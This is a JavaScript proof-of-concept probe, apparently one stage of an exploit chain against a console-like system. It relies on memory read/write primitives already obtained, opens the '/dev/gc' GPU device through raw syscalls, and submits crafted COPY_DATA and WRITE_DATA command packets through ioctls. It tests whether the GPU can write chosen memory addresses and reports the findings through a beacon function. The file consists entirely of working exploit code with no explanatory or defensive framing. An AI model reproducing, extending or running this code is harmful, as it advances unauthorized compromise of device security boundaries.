// probe471 — frame-format diagnostic: (a) can a packet start at stream dword4?
// (b) does 0xc0043700 (count=4) write two data dwords?
// F1 COPY_DATA dw4 reads the known ring 0xf800044000 (expect 0xc0023f00).
// F2 2-dword WRITE_DATA dw4 writes 0x11223344/0x55667788 to 0xf800145000.
// F3/F4 read those two dwords. 4 frames total.
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const HILO = 0x000000f8;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let post1 = -1, post2 = -1, post3 = -1;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function ibtail(F) {
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
}
function copydw4(lo, hi) {
  zero(F); ibtail(F);
  write32(F + 0x00, 0xc0044000); // dw4 header
  write32(F + 0x04, 0x00100002); // dw5 src_sel=2 TC/L2, dst_sel=0, confirm
  write32(F + 0x08, lo);         // dw6
  write32(F + 0x0c, hi);         // dw7
  write32(F + 0x10, 0x0000226e); // dw8
  write32(F + 0x14, 0);          // dw9
}
function w2dw4(d0, d1, lo, hi) {
  zero(F); ibtail(F);
  write32(F + 0x00, 0xc0043700); // dw4 WRITE_DATA count=4 (2 data)
  write32(F + 0x04, 0x00000200); // dw5 dst_sel=2
  write32(F + 0x08, lo);         // dw6
  write32(F + 0x0c, hi);         // dw7
  write32(F + 0x10, d0);         // dw8
  write32(F + 0x14, d1);         // dw9
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 9;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function oracle() { return Number((u64(ro) >> 8n) & 0xffffffffn); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, ER];
  if (R === 1) { copydw4(0x00044000, HILO); return [FR('f1'), CL('c1'), ER]; }
  if (R === 2) return [RD('r1'), ER];
  if (R === 3) { w2dw4(0x11223344, 0x55667788, 0x00145000, HILO); return [FR('f2'), CL('c2'), ER]; }
  if (R === 4) { copydw4(0x00145000, HILO); return [FR('f3'), CL('c3'), ER]; }
  if (R === 5) return [RD('r2'), ER];
  if (R === 6) { copydw4(0x00145004, HILO); return [FR('f4'), CL('c4'), ER]; }
  if (R === 7) return [RD('r3'), ER];
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); beacon('P471O', `fd=${fd}`); return false; }
  if (R === 2) { post1 = oracle(); beacon('P471A', `ring=0x${post1.toString(16)}`); return false; }
  if (R === 5) { post2 = oracle(); beacon('P471B', `w0=0x${post2.toString(16)}`); return false; }
  if (R === 7) { post3 = oracle(); beacon('P471C', `w1=0x${post3.toString(16)}`); return false; }
  if (R === 8) {
    beacon('P471', `ring=0x${post1.toString(16)}|w0=0x${post2.toString(16)}|w1=0x${post3.toString(16)}|dw4=${post1 === 0xc0023f00 ? 1 : 0}|w2=${post2 === 0x11223344 && post3 === 0x55667788 ? 1 : 0}`);
    return false;
  }
  return false;
}
function poc_finish() {}
